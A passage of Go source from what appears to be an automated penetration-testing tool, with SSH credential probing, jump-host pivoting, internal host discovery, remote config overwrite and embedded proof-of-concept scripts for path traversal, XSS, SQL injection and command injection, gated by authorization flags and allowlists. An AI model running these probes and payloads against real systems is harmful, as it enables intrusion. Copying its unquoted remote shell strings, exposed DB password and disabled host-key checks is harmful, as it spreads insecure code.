		return "", fmt.Errorf("credential_test_approved must be true before credential validation")
	}
	if !hostAllowed(strings.TrimSpace(input.Host), input.AllowedHosts) {
		return "", fmt.Errorf("host %q is not in allowed_hosts", input.Host)
	}
	if !kaliSafeUsername(input.Username) {
		return "", fmt.Errorf("username contains unsupported characters")
	}
	if strings.TrimSpace(input.Password) == "" {
		return "", fmt.Errorf("password is required")
	}
	if err := kaliReadOnlyCommand(input.Command); err != nil {
		return toJSON(map[string]any{
			"kind": "kali_ssh_probe", "status": "rejected", "host": input.Host,
			"port": input.Port, "username": input.Username, "command": input.Command,
			"reason": err.Error(), "stdout": "", "stderr": "", "exit_code": 0,
			"credential_test_approved": true,
		})
	}
	port := input.Port
	if port == 0 {
		port = 22
	}
	password := base64.StdEncoding.EncodeToString([]byte(input.Password))
	readCommand := base64.StdEncoding.EncodeToString([]byte(strings.TrimSpace(input.Command)))
	script := fmt.Sprintf(`set -e
P=$(printf '%%s' '%s' | base64 -d)
C=$(printf '%%s' '%s' | base64 -d)
unset TMPDIR TEMP TMP
A=/tmp/goflow-askpass-$$
cat > "$A" <<'ASKPASS'
#!/bin/sh
echo "$ASKPASS_PASSWORD"
ASKPASS
chmod 700 "$A"
export ASKPASS_PASSWORD="$P" SSH_ASKPASS="$A" SSH_ASKPASS_REQUIRE=force DISPLAY=:0
setsid ssh -p %d -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=15 %s@%s "$C"
`, password, readCommand, port, strings.TrimSpace(input.Username), strings.TrimSpace(input.Host))
	encodedScript := base64.StdEncoding.EncodeToString([]byte(script))
	launcher := fmt.Sprintf("printf '%%s' '%s' | base64 -d | bash", encodedScript)
	stdout, stderr, exitCode, runErr := runKaliWSL(ctx, []string{"bash", "-lc", launcher}, input.TimeoutSeconds)
	status := "ok"
	if exitCode != 0 || runErr != nil {
		status = "failed"
	}
	result := map[string]any{
		"kind": "kali_ssh_probe", "status": status, "host": input.Host, "port": port,
		"username": input.Username, "command": input.Command, "stdout": stdout, "stderr": stderr,
		"exit_code": exitCode, "credential_test_approved": true,
	}
	if status != "ok" {
		result["error"] = kaliErrorOutput(stdout, stderr, exitCode)
	}
	return toJSON(result)
}

func runKaliNuclei(ctx context.Context, input kaliNucleiInput) ([]finding, error) {
	parsed, err := validateURL(input.URL, input.AllowedHosts, input.Authorized)
	if err != nil {
		return nil, err
	}
	if len(input.TemplateIDs) == 0 {
		return nil, fmt.Errorf("template_ids is required for Kali nuclei validation")
	}
	templateIDs := make([]string, 0, len(input.TemplateIDs))
	for _, id := range input.TemplateIDs {
		id = strings.TrimSpace(id)
		if id == "" || strings.ContainsAny(id, ",;|&><` \n\r") {
			return nil, fmt.Errorf("template id %q is invalid", id)
		}
		templateIDs = append(templateIDs, id)
	}
	timeout := input.TimeoutSeconds
	if timeout <= 0 {
		timeout = 60
	}
	maxFindings := input.MaxFindings
	if maxFindings <= 0 {
		maxFindings = 100
	}
	args := []string{"nuclei", "-u", parsed.String(), "-jsonl", "-silent", "-no-color", "-nc", "-stats=false", "-timeout", strconv.Itoa(minInt(timeout, 60)), "-retries", "0", "-disable-update-check", "-id", strings.Join(templateIDs, ",")}
	if len(input.Severity) > 0 {
		args = append(args, "-severity", strings.Join(input.Severity, ","))
	}
	quoted := make([]string, 0, len(args))
	for _, arg := range args {
		quoted = append(quoted, kaliShellQuote(arg))
	}
	script := "unset TMPDIR TEMP TMP; exec " + strings.Join(quoted, " ")
	stdout, stderr, exitCode, runErr := runKaliWSL(ctx, []string{"bash", "-lc", script}, timeout)
	if exitCode != 0 || runErr != nil {
		detail := kaliErrorOutput(stdout, stderr, exitCode)
		if detail == "" {
			detail = "kali nuclei scan failed"
		}
		return nil, fmt.Errorf("kali nuclei scan failed (exit %d): %s | stdout=%q stderr=%q", exitCode, firstLine(detail), truncateForError(stdout), truncateForError(stderr))
	}
	return parseNucleiJSONL([]byte(stdout), maxFindings), nil
}

func truncateForError(value string) string {
	value = strings.TrimSpace(value)
	if len(value) > 300 {
		return value[:300]
	}
	return value
}

func minInt(a, b int) int {
	if a < b {
		return a
	}
	return b
}

func runSSHPivotProbe(ctx context.Context, jumpHost, jumpUsername, targetHost string, targetPort int, username, keyPath, command string, allowedHosts []string, authorized bool, timeoutSeconds int) (string, error) {
	if !authorized {
		return "", fmt.Errorf("authorized_scope must be true before pivot")
	}
	if !hostIsAllowed(jumpHost, allowedHosts) || !hostIsAllowed(targetHost, allowedHosts) {
		return "", fmt.Errorf("jump and target must both be in allowed_hosts")
	}
	command = strings.TrimSpace(command)
	allow := []string{"id", "whoami", "hostname", "uname", "pwd", "ip addr", "ip route", "cat /etc/hosts", "df -h", "df -h /", "free -m", "uptime", "systemctl --failed", "ss -lntup", "ss -lnt", "ss -lntp", "ss -tlnp", "ss", "ls"}
	ok := false
	for _, prefix := range allow {
		if command == prefix || strings.HasPrefix(command, prefix+" ") {
			ok = true
			break
		}
	}
	if !ok {
		return "", fmt.Errorf("command is not in readonly allowlist: %s", command)
	}
	if strings.TrimSpace(jumpUsername) == "" {
		jumpUsername = username
	}
	if timeoutSeconds <= 0 {
		timeoutSeconds = 45
	}
	runCtx, cancel := context.WithTimeout(ctx, time.Duration(timeoutSeconds)*time.Second)
	defer cancel()
	if targetPort <= 0 {
		targetPort = 22
	}
	args := []string{"-i", keyPath, "-F", "NUL", "-o", "BatchMode=yes", "-o", "ConnectTimeout=10", "-o", "ServerAliveInterval=5", "-o", "ServerAliveCountMax=2", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=NUL", "-J", jumpUsername + "@" + jumpHost, "-p", strconv.Itoa(targetPort), username + "@" + targetHost, command}
	cmd := exec.CommandContext(runCtx, "ssh", args...)
	cmd.Env = externalToolEnv()
	stdout := &limitedBuffer{limit: 1 << 20}
	stderr := &limitedBuffer{limit: 64 << 10}
	cmd.Stdout = stdout
	cmd.Stderr = stderr
	err := cmd.Run()
	exitCode := 0
	if err != nil {
		exitCode = 1
		var exitErr *exec.ExitError
		if errors.As(err, &exitErr) {
			exitCode = exitErr.ExitCode()
		}
	}
	status := "confirmed"
	if exitCode != 0 {
		status = "not_confirmed"
	}
	return toJSON(map[string]any{"tool": "ssh_pivot_probe", "jump_host": jumpHost, "target_host": targetHost, "target_port": targetPort, "args": args, "command": command, "status": status, "exit_code": exitCode, "stdout": string(stdout.Bytes()), "stderr": string(stderr.Bytes())})
}

func runRemoteConfigChangeAction(ctx context.Context, host, username, keyPath, path, content string, allowedPaths []string, authorized, apply bool, action, backupPath string, timeoutSeconds int) (string, error) {
	if strings.EqualFold(strings.TrimSpace(action), "rollback") {
		if !authorized {
			return "", fmt.Errorf("authorized_scope must be true before rollback")
		}
		if strings.TrimSpace(backupPath) == "" {
			return "", fmt.Errorf("backup_path is required for rollback")
		}
		cleanPath := filepath.ToSlash(filepath.Clean(path))
		allowed := false
		for _, prefix := range allowedPaths {
			if strings.HasPrefix(cleanPath, filepath.ToSlash(filepath.Clean(prefix))) {
				allowed = true
				break
			}
		}
		if !allowed {
			return "", fmt.Errorf("path %q is outside allowed_paths", cleanPath)
		}
		if timeoutSeconds <= 0 {
			timeoutSeconds = 30
		}
		remote := fmt.Sprintf("set -e; test -f %s; cp -f %s %s; cat %s | base64 -w0", backupPath, backupPath, cleanPath, cleanPath)
		runCtx, cancel := context.WithTimeout(ctx, time.Duration(timeoutSeconds)*time.Second)
		defer cancel()
		args := []string{"-i", keyPath, "-F", "NUL", "-o", "BatchMode=yes", "-o", "ConnectTimeout=10", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=NUL", username + "@" + host, remote}
		cmd := exec.CommandContext(runCtx, "ssh", args...)
		cmd.Env = externalToolEnv()
		stdout := &limitedBuffer{limit: 1 << 20}
		stderr := &limitedBuffer{limit: 64 << 10}
		cmd.Stdout = stdout
		cmd.Stderr = stderr
		err := cmd.Run()
		exitCode := 0
		if err != nil {
			exitCode = 1
			var exitErr *exec.ExitError
			if errors.As(err, &exitErr) {
				exitCode = exitErr.ExitCode()
			}
		}
		status := "ok"
		if exitCode != 0 {
			status = "error"
		}
		return toJSON(map[string]any{"tool": "remote_config_change", "action": "rollback", "host": host, "path": cleanPath, "backup_path": backupPath, "status": status, "exit_code": exitCode, "stdout": string(stdout.Bytes()), "stderr": string(stderr.Bytes())})
	}
	return runRemoteConfigChange(ctx, host, username, keyPath, path, content, allowedPaths, authorized, apply, timeoutSeconds)
}

func runRemoteConfigChange(ctx context.Context, host, username, keyPath, path, content string, allowedPaths []string, authorized, apply bool, timeoutSeconds int) (string, error) {
	if !authorized {
		return "", fmt.Errorf("authorized_scope must be true before remote config change")
	}
	cleanPath := filepath.ToSlash(filepath.Clean(path))
	allowed := false
	for _, prefix := range allowedPaths {
		if strings.HasPrefix(cleanPath, filepath.ToSlash(filepath.Clean(prefix))) {
			allowed = true
			break
		}
	}
	if !allowed {
		return "", fmt.Errorf("path %q is outside allowed_paths", cleanPath)
	}
	if timeoutSeconds <= 0 {
		timeoutSeconds = 30
	}
	encoded := base64.StdEncoding.EncodeToString([]byte(content))
	backup := cleanPath + ".goflow.bak.20261130"
	remote := fmt.Sprintf(`set -e; before=$(cat %s 2>/dev/null | base64 -w0 || true); cp -f %s %s 2>/dev/null || true; echo %s | base64 -d > %s; after=$(cat %s | base64 -w0); echo BEFORE:$before; echo AFTER:$after; echo BACKUP:%s`, cleanPath, cleanPath, backup, encoded, cleanPath, cleanPath, backup)
	if !apply {
		remote = fmt.Sprintf(`set -e; before=$(cat %s 2>/dev/null | base64 -w0 || true); echo BEFORE:$before; echo WOULD:%s`, cleanPath, encoded)
	}
	runCtx, cancel := context.WithTimeout(ctx, time.Duration(timeoutSeconds)*time.Second)
	defer cancel()
	args := []string{"-i", keyPath, "-F", "NUL", "-o", "BatchMode=yes", "-o", "ConnectTimeout=10", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=NUL", username + "@" + host, remote}
	cmd := exec.CommandContext(runCtx, "ssh", args...)
	cmd.Env = externalToolEnv()
	stdout := &limitedBuffer{limit: 1 << 20}
	stderr := &limitedBuffer{limit: 64 << 10}
	cmd.Stdout = stdout
	cmd.Stderr = stderr
	err := cmd.Run()
	exitCode := 0
	if err != nil {
		exitCode = 1
		var exitErr *exec.ExitError
		if errors.As(err, &exitErr) {
			exitCode = exitErr.ExitCode()
		}
	}
	status := "ok"
	if exitCode != 0 {
		status = "error"
	}
	return toJSON(map[string]any{"tool": "remote_config_change", "host": host, "path": cleanPath, "apply": apply, "status": status, "exit_code": exitCode, "stdout": string(stdout.Bytes()), "stderr": string(stderr.Bytes())})
}

func runReadonlyDBProbeSSH(ctx context.Context, sshHost, sshUser, keyPath, container, dbUser, dbPassword, database, query string, authorized bool, timeoutSeconds int) (string, error) {
	if !authorized {
		return "", fmt.Errorf("authorized_scope must be true before DB probe")
	}
	q := strings.TrimSpace(strings.TrimSuffix(query, ";"))
	if q == "" || strings.Contains(q, ";") || !regexp.MustCompile(`(?i)^(select|show|describe|desc)\b`).MatchString(q) || regexp.MustCompile(`(?i)\b(insert|update|delete|drop|alter|create|replace|grant|revoke|truncate)\b`).MatchString(q) {
		return "", fmt.Errorf("only a single read-only statement is allowed")
	}
	if timeoutSeconds <= 0 {
		timeoutSeconds = 20
	}
	escaped := strings.ReplaceAll(q, "'", "'\\''")
	remote := fmt.Sprintf("docker exec %s mysql -u%s -p%s -D %s -e '%s'", container, dbUser, dbPassword, database, escaped)
	runCtx, cancel := context.WithTimeout(ctx, time.Duration(timeoutSeconds)*time.Second)
	defer cancel()
	args := []string{"-i", keyPath, "-F", "NUL", "-o", "BatchMode=yes", "-o", "ConnectTimeout=10", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=NUL", sshUser + "@" + sshHost, remote}
	cmd := exec.CommandContext(runCtx, "ssh", args...)
	cmd.Env = externalToolEnv()
	stdout := &limitedBuffer{limit: 1 << 20}
	stderr := &limitedBuffer{limit: 64 << 10}
	cmd.Stdout = stdout
	cmd.Stderr = stderr
	err := cmd.Run()
	exitCode := 0
	if err != nil {
		exitCode = 1
		var exitErr *exec.ExitError
		if errors.As(err, &exitErr) {
			exitCode = exitErr.ExitCode()
		}
	}
	status := "ok"
	if exitCode != 0 {
		status = "error"
	}
	return toJSON(map[string]any{"tool": "readonly_db_probe_ssh", "ssh_host": sshHost, "container": container, "database": database, "query": q, "status": status, "exit_code": exitCode, "stdout": string(stdout.Bytes()), "stderr": string(stderr.Bytes())})
}

func runLateralDiscovery(ctx context.Context, host, username, keyPath string, allowedHosts []string, authorized bool, timeoutSeconds int) (string, error) {
	if !authorized {
		return "", fmt.Errorf("authorized_scope must be true before lateral discovery")
	}
	if !hostIsAllowed(host, allowedHosts) {
		return "", fmt.Errorf("host %s is not in allowed_hosts", host)
	}
	if timeoutSeconds <= 0 {
		timeoutSeconds = 45
	}
	commands := []string{"ip addr", "ip route", "arp -a", "cat /etc/hosts", "ss -lntup"}
	outputs := map[string]string{}
	ips := map[string]bool{}
	ipRe := regexp.MustCompile(`\b(?:10|172|192)\.\d{1,3}\.\d{1,3}\.\d{1,3}\b`)
	for _, command := range commands {
		runCtx, cancel := context.WithTimeout(ctx, time.Duration(timeoutSeconds)*time.Second)
		args := []string{"-i", keyPath, "-F", "NUL", "-o", "BatchMode=yes", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=NUL", username + "@" + host, command}
		cmd := exec.CommandContext(runCtx, "ssh", args...)
		cmd.Env = externalToolEnv()
		out := &limitedBuffer{limit: 256 << 10}
		cmd.Stdout = out
		cmd.Stderr = out
		err := cmd.Run()
		cancel()
		text := string(out.Bytes())
		outputs[command] = text
		if err == nil {
			for _, ip := range ipRe.FindAllString(text, -1) {
				if ip != host {
					ips[ip] = true
				}
			}
		}
	}
	targets := make([]string, 0, len(ips))
	for ip := range ips {
		targets = append(targets, ip)
	}
	sort.Strings(targets)
	return toJSON(map[string]any{"tool": "lateral_discovery", "host": host, "targets": targets, "commands": outputs, "read_only": true})
}

func runReadonlyDBProbe(ctx context.Context, driver, host string, port int, user, password, database, query string, authorized bool, timeoutSeconds int) (string, error) {
	if !authorized {
		return "", fmt.Errorf("authorized_scope must be true before DB probe")
	}
	if timeoutSeconds <= 0 {
		timeoutSeconds = 15
	}
	script := ""
	roots := append([]string(nil), installRoots()...)
	for _, key := range []string{"GOFLOW_DATA_ROOT", "GOFLOW_WORKSPACE_ROOT"} {
		if root := strings.TrimSpace(os.Getenv(key)); root != "" {
			roots = append([]string{root}, roots...)
		}
	}
	for _, root := range roots {
		candidate := filepath.Join(root, "scripts", "readonly_db_probe.py")
		if info, err := os.Stat(candidate); err == nil && !info.IsDir() {
			script = candidate
			break
		}
	}
	if script == "" {
		return "", fmt.Errorf("readonly_db_probe.py not found")
	}
	python := strings.TrimSpace(os.Getenv("GOFLOW_PYTHON"))
	if python == "" {
		python = defaultExternalPython()
	}
	runCtx, cancel := context.WithTimeout(ctx, time.Duration(timeoutSeconds)*time.Second)
	defer cancel()
	args := []string{script, "--driver", driver, "--database", database, "--query", query, "--max-rows", "20", "--timeout", strconv.Itoa(timeoutSeconds)}
	if host != "" {
		args = append(args, "--host", host)
	}
	if port > 0 {
		args = append(args, "--port", strconv.Itoa(port))
	}
	if user != "" {
		args = append(args, "--user", user)
	}
	if password != "" {
		args = append(args, "--password", password)
	}
	command := exec.CommandContext(runCtx, python, args...)
	command.Env = externalToolEnv()
	stdout := &limitedBuffer{limit: 1 << 20}
	stderr := &limitedBuffer{limit: 64 << 10}
	command.Stdout = stdout
	command.Stderr = stderr
	runErr := command.Run()
	exitCode := 0
	if runErr != nil {
		exitCode = 1
		var exitErr *exec.ExitError
		if errors.As(runErr, &exitErr) {
			exitCode = exitErr.ExitCode()
		}
	}
	status := "ok"
	if exitCode != 0 {
		status = "error"
	}
	return toJSON(map[string]any{"tool": "readonly_db_probe", "driver": driver, "database": database, "status": status, "exit_code": exitCode, "stdout": string(stdout.Bytes()), "stderr": string(stderr.Bytes())})
}

func runReadonlyCommandProbe(ctx context.Context, host string, port int, username, keyPath, command string, allowedHosts []string, authorized bool, timeoutSeconds int) (string, error) {
	if !authorized {
		return "", fmt.Errorf("authorized_scope must be true before readonly command probe")
	}
	host = strings.TrimSpace(host)
	if host == "" {
		return "", fmt.Errorf("host is required")
	}
	if !hostIsAllowed(host, allowedHosts) {
		return "", fmt.Errorf("host %s is not in allowed_hosts", host)
	}
	command = strings.TrimSpace(command)
	allow := []string{"id", "whoami", "hostname", "uname", "pwd", "ip addr", "ip route", "arp -a", "cat /etc/hosts", "df -h", "df -h /", "free -m", "uptime", "systemctl --failed", "ss -lntup", "ss -lnt", "ss -lntp", "ss -tlnp", "ss", "netstat -lnt", "netstat -tlnp", "ls"}
	allowed := false
	for _, prefix := range allow {
		if command == prefix || strings.HasPrefix(command, prefix+" ") {
			allowed = true
			break
		}
	}
	if !allowed {
		return "", fmt.Errorf("command is not in readonly allowlist: %s", command)
	}
	if timeoutSeconds <= 0 {
		timeoutSeconds = 30
	}
	runCtx, cancel := context.WithTimeout(ctx, time.Duration(timeoutSeconds)*time.Second)
	defer cancel()
	if port <= 0 {
		port = 22
	}
	args := []string{"-i", keyPath, "-F", "NUL", "-o", "BatchMode=yes", "-o", "ConnectTimeout=10", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=NUL", "-p", strconv.Itoa(port), username + "@" + host, command}
	commandCtx := exec.CommandContext(runCtx, "ssh", args...)
	commandCtx.Env = externalToolEnv()
	stdout := &limitedBuffer{limit: 1 << 20}
	stderr := &limitedBuffer{limit: 64 << 10}
	commandCtx.Stdout = stdout
	commandCtx.Stderr = stderr
	runErr := commandCtx.Run()
	exitCode := 0
	if runErr != nil {
		exitCode = 1
		var exitErr *exec.ExitError
		if errors.As(runErr, &exitErr) {
			exitCode = exitErr.ExitCode()
		}
	}
	status := "confirmed"
	if exitCode != 0 {
		status = "not_confirmed"
	}
	return toJSON(map[string]any{"tool": "readonly_command_probe", "host": host, "command": command, "status": status, "exit_code": exitCode, "stdout": string(stdout.Bytes()), "stderr": string(stderr.Bytes())})
}

func hostIsAllowed(host string, allowed []string) bool {
	host = strings.ToLower(strings.TrimSpace(host))
	for _, item := range allowed {
		item = strings.ToLower(strings.TrimSpace(item))
		if item == "" {
			continue
		}
		if host == item || strings.HasSuffix(host, "."+item) {
			return true
		}
	}
	return false
}

func runPOCAutoGen(ctx context.Context, cve, vulnType, baseURL, param string, allowedHosts []string, authorized bool, timeoutSeconds int) (string, error) {
	if !authorized {
		return "", fmt.Errorf("authorized_scope must be true before PoC autogen")
	}
	code := ""
	switch vulnType {
	case "path_traversal":
		code = `import json,sys,urllib.request,urllib.error
base=sys.argv[sys.argv.index("--base-url")+1].rstrip("/")
paths=["/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd","/.%2e/.%2e/.%2e/.%2e/etc/passwd"]
markers=[];statuses=[]
for p in paths:
 try:
  r=urllib.request.urlopen(base+p,timeout=10); b=r.read(65536).decode("utf-8","replace"); statuses.append(r.status)
  if "root:x:0:0:" in b: markers.append("passwd marker at "+p)
 except Exception as e: statuses.append(str(e))
print(json.dumps({"status":"confirmed" if markers else "not_confirmed","http_status":statuses,"markers":markers,"read_only":True}))`
	case "xss_reflection":
		code = `import json,sys,urllib.request,urllib.parse
base=sys.argv[sys.argv.index("--base-url")+1]; param=sys.argv[sys.argv.index("--param")+1] if "--param" in sys.argv else "q"; marker="gfxss9491"
url=base+("&" if "?" in base else "?")+urllib.parse.quote(param)+"="+urllib.parse.quote("<img src=x onerror="+marker+">")
r=urllib.request.urlopen(url,timeout=10);b=r.read(65536).decode("utf-8","replace")
print(json.dumps({"status":"confirmed" if marker in b else "not_confirmed","http_status":r.status,"markers":[marker] if marker in b else [],"read_only":True}))`
	case "sqli_boolean":
		code = `import json,sys,urllib.request,urllib.parse
base=sys.argv[sys.argv.index("--base-url")+1]; param=sys.argv[sys.argv.index("--param")+1] if "--param" in sys.argv else "id"; sep="&" if "?" in base else "?"
def get(v):
 r=urllib.request.urlopen(base+sep+urllib.parse.quote(param)+"="+urllib.parse.quote(v),timeout=10);return r.status,r.read(65536)
a,ta=get("1' AND '1'='1"); b,tb=get("1' AND '1'='2"); diff=abs(len(ta)-len(tb))
print(json.dumps({"status":"confirmed" if diff>20 else "not_confirmed","http_status":[a,b],"length_diff":diff,"read_only":True}))`
	case "command_injection":
		code = `import json,sys,urllib.request,urllib.parse
base=sys.argv[sys.argv.index("--base-url")+1]; param=sys.argv[sys.argv.index("--param")+1] if "--param" in sys.argv else "cmd"
url=base+("&" if "?" in base else "?")+urllib.parse.quote(param)+"="+urllib.parse.quote("127.0.0.1;id")
r=urllib.request.urlopen(url,timeout=10);b=r.read(65536).decode("utf-8","replace")
print(json.dumps({"status":"confirmed" if "uid=" in b else "not_confirmed","http_status":r.status,"markers":["uid="] if "uid=" in b else [],"read_only":True}))`
	default:
		return "", fmt.Errorf("unsupported vuln_type %q", vulnType)
	}
	args := []string{}
	if strings.TrimSpace(param) != "" {
		args = append(args, "--param", param)
	}
	name := "auto-" + strings.ToLower(strings.ReplaceAll(cve, "-", "_")) + "-" + vulnType
	return runPOCGenerateRun(ctx, name, code, baseURL, allowedHosts, authorized, args, timeoutSeconds)
}

func runPOCGenerateRun(ctx context.Context, name, code, baseURL string, allowedHosts []string, authorized bool, scriptArgs []string, timeoutSeconds int) (string, error) {
	if !authorized {
		return "", fmt.Errorf("authorized_scope must be true before generated PoC")
	}
	parsed, err := validateURL(baseURL, allowedHosts, true)
	if err != nil {
		return "", err
	}
	name = strings.TrimSpace(name)
	if name == "" {
		return "", fmt.Errorf("poc name is required")
	}
	name = strings.Map(func(r rune) rune {
		if (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') || r == '-' || r == '_' {
			return r
		}
		return '-'
	}, name)
	if !strings.HasSuffix(strings.ToLower(name), ".py") {
		name += ".py"
	}
	if len(code) > 20000 {
		return "", fmt.Errorf("poc code is too large")
	}
	root := strings.TrimSpace(os.Getenv("GOFLOW_WORKSPACE_ROOT"))
	if root == "" {
		root = os.TempDir()
	}
	dir := filepath.Join(root, "pocs", "generated")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return "", err
	}
	path := filepath.Join(dir, name)
	if err := os.WriteFile(path, []byte(code), 0o600); err != nil {
		return "", err
	}
	if timeoutSeconds <= 0 {
		timeoutSeconds = 60
	}
	python := strings.TrimSpace(os.Getenv("GOFLOW_PYTHON"))
	if python == "" {
		python = defaultExternalPython()
	}
	runCtx, cancel := context.WithTimeout(ctx, time.Duration(timeoutSeconds)*time.Second)
	defer cancel()
	args := append([]string{path, "--base-url", parsed.String()}, scriptArgs...)
	command := exec.CommandContext(runCtx, python, args...)
	command.Env = externalToolEnv()
	stdout := &limitedBuffer{limit: 1 << 20}
	stderr := &limitedBuffer{limit: 64 << 10}
	command.Stdout = stdout
	command.Stderr = stderr
	runErr := command.Run()
	exitCode := 0
	if runErr != nil {
		exitCode = 1
		var exitErr *exec.ExitError
		if errors.As(runErr, &exitErr) {
			exitCode = exitErr.ExitCode()
		}
	}
	status := "confirmed"
	if exitCode != 0 {
		status = "not_confirmed"
	}
	return toJSON(map[string]any{"tool": "poc_generate_run", "script": path, "base_url": parsed.String(), "status": status, "exit_code": exitCode, "stdout": string(stdout.Bytes()), "stderr": string(stderr.Bytes())})
}

func runPOCScript(ctx context.Context, scriptPath, baseURL string, allowedHosts []string, authorized bool, scriptArgs []string, timeoutSeconds int) (string, error) {
	if !authorized {
		return "", fmt.Errorf("authorized_scope must be true before PoC script")
	}
	parsed, err := validateURL(baseURL, allowedHosts, true)
	if err != nil {
		return "", err
	}
	cleaned := filepath.Clean(strings.TrimSpace(scriptPath))
	if !strings.HasSuffix(strings.ToLower(cleaned), ".py") {
		return "", fmt.Errorf("poc script must be a .py file")
	}
	if strings.Contains(cleaned, "..") {
		return "", fmt.Errorf("poc script path must not contain ..")
	}
	var resolved string
	for _, root := range append([]string{os.Getenv("GOFLOW_DATA_ROOT"), os.Getenv("GOFLOW_WORKSPACE_ROOT")}, installRoots()...) {
		if strings.TrimSpace(root) == "" {
			continue
		}
		for _, sub := range []string{"", "examples/red-team/pocs", "pocs"} {
			candidate := filepath.Join(root, sub, cleaned)
			if info, statErr := os.Stat(candidate); statErr == nil && !info.IsDir() {
				resolved = candidate
				break
			}
		}
		if resolved != "" {
			break
		}
	}
	if resolved == "" {
		return "", fmt.Errorf("poc script not found under workspace or examples/red-team/pocs: %s", cleaned)
	}
	if timeoutSeconds <= 0 {
		timeoutSeconds = 60
	}
	python := strings.TrimSpace(os.Getenv("GOFLOW_PYTHON"))
	if python == "" {
		python = defaultExternalPython()
	}
	runCtx, cancel := context.WithTimeout(ctx, time.Duration(timeoutSeconds)*time.Second)
	defer cancel()
	args := append([]string{resolved, "--base-url", parsed.String()}, scriptArgs...)
	command := exec.CommandContext(runCtx, python, args...)
	command.Env = externalToolEnv()
	stdout := &limitedBuffer{limit: 1 << 20}
	stderr := &limitedBuffer{limit: 64 << 10}
	command.Stdout = stdout
	command.Stderr = stderr
	runErr := command.Run()
	exitCode := 0
	if runErr != nil {
		exitCode = 1
		var exitErr *exec.ExitError
		if errors.As(runErr, &exitErr) {
			exitCode = exitErr.ExitCode()
		}
	}
	status := "confirmed"
	if exitCode != 0 {
		status = "not_confirmed"
	}
	return toJSON(map[string]any{"tool": "poc_script", "script": resolved, "base_url": parsed.String(), "status": status, "exit_code": exitCode, "stdout": string(stdout.Bytes()), "stderr": string(stderr.Bytes())})
}

type vulnCandidateService struct {
	Port    int
	Product string
	Version string
}
type vulnCandidateEndpoint struct {
	URL    string
	Method string
	Params []string
	Forms  []string
}

type knowledgeTemplate struct {
	ID   string
	Name string
	Path string
	CVEs []string
	Text string
}

var knowledgeOnce sync.Once
var knowledgeTemplates []knowledgeTemplate
var knowledgeErr error

func loadKnowledgeTemplates() ([]knowledgeTemplate, error) {
	knowledgeOnce.Do(func() {
		root := nucleiTemplatesDir()
		if root == "" {
			knowledgeErr = fmt.Errorf("nuclei templates directory not found")
			return
		}
		filepath.WalkDir(root, func(path string, entry fs.DirEntry, err error) error {
			if err != nil || entry.IsDir() || !strings.HasSuffix(strings.ToLower(entry.Name()), ".yaml") {
				return nil
			}
			data, readErr := os.ReadFile(path)
			if readErr != nil {
				return nil
			}
			text := string(data)
			id := ""
			name := ""
			for _, line := range strings.Split(text, "\n") {
				trim := strings.TrimSpace(line)
				if strings.HasPrefix(trim, "id:") && id == "" {
					id = strings.Trim(strings.TrimSpace(strings.TrimPrefix(trim, "id:")), "\"'")
				}
				if strings.HasPrefix(trim, "name:") && name == "" {
					name = strings.Trim(strings.TrimSpace(strings.TrimPrefix(trim, "name:")), "\"'")
				}
			}
			cves := regexp.MustCompile(`(?i)CVE-\d{4}-\d{4,7}`).FindAllString(text, -1)
			if id == "" {
				id = strings.TrimSuffix(entry.Name(), ".yaml")
			}
			knowledgeTemplates = append(knowledgeTemplates, knowledgeTemplate{ID: id, Name: name, Path: path, CVEs: dedupeStringList(cves), Text: strings.ToLower(id + " " + name + " " + entry.Name() + " " + strings.Join(cves, " "))})
			return nil
		})
	})
	return knowledgeTemplates, knowledgeErr
}

func dedupeStringList(values []string) []string {
	seen := map[string]bool{}
	out := []string{}
	for _, v := range values {
		v = strings.ToUpper(v)
		if !seen[v] {
			seen[v] = true
			out = append(out, v)
		}
	}
	return out
}

func crosscheckFindings(product, version string, codeFindings []map[string]any, endpoints, params []string, limit int) map[string]any {
	templates, err := loadKnowledgeTemplates()
	if err != nil {
		return map[string]any{"error": err.Error()}
	}
	productKey := strings.ToLower(strings.TrimSpace(product))
	if fields := strings.Fields(productKey); len(fields) > 0 {
		productKey = fields[0]
	}
	candidates := []map[string]any{}
	for _, item := range templates {
		if productKey != "" && !strings.Contains(item.Text, productKey) {
			continue
		}
		if strings.TrimSpace(version) != "" && !strings.Contains(item.Text, strings.ToLower(strings.TrimSpace(version))) {
			continue
		}
		cve := ""
		if len(item.CVEs) > 0 {
			cve = item.CVEs[0]
		}
		candidates = append(candidates, map[string]any{"cve": cve, "template": item.ID, "name": item.Name})
	}
	ranked := rankCandidates(product, version, candidates, codeFindings, endpoints, params, limit)
	return map[string]any{"tool": "crosscheck_findings", "product": product, "version": version, "knowledge_candidates": len(candidates), "whitebox_findings": len(codeFindings), "ranked": ranked["ranked"], "note": "Black-box knowledge + white-box findings correlated; ranking is not confirmation."}
}

func runDeployContainer(ctx context.Context, host, username, keyPath, remoteDir, image, containerName string, hostPort, appPort int, command string, authorized bool, timeoutSeconds int) (string, error) {
	if !authorized {
		return "", fmt.Errorf("authorized_scope must be true before deploy")
	}
	if hostPort <= 0 || appPort <= 0 {
		return "", fmt.Errorf("host_port and app_port are required")
	}
	if strings.TrimSpace(command) == "" {
		command = "python app.py"
	}
	if !strings.Contains(command, "pip install") {
		command = "pip install --no-cache-dir flask; " + command
	}
	if timeoutSeconds <= 0 {
		timeoutSeconds = 90
	}
	remote := fmt.Sprintf(`set -e; docker rm -f %s >/dev/null 2>&1 || true; docker run -d --name %s -p %d:%d -v %s:/app -w /app %s sh -c %q; code=000; for i in $(seq 1 60); do code=$(curl -s -o /dev/null -w '%%{http_code}' http://127.0.0.1:%d/ || true); if [ "$code" = "200" ]; then break; fi; sleep 2; done; echo HEALTH:$code; docker ps --filter name=%s --format '{{.Names}} {{.Status}} {{.Ports}}'; test "$code" = "200"`, containerName, containerName, hostPort, appPort, remoteDir, image, command, hostPort, containerName)
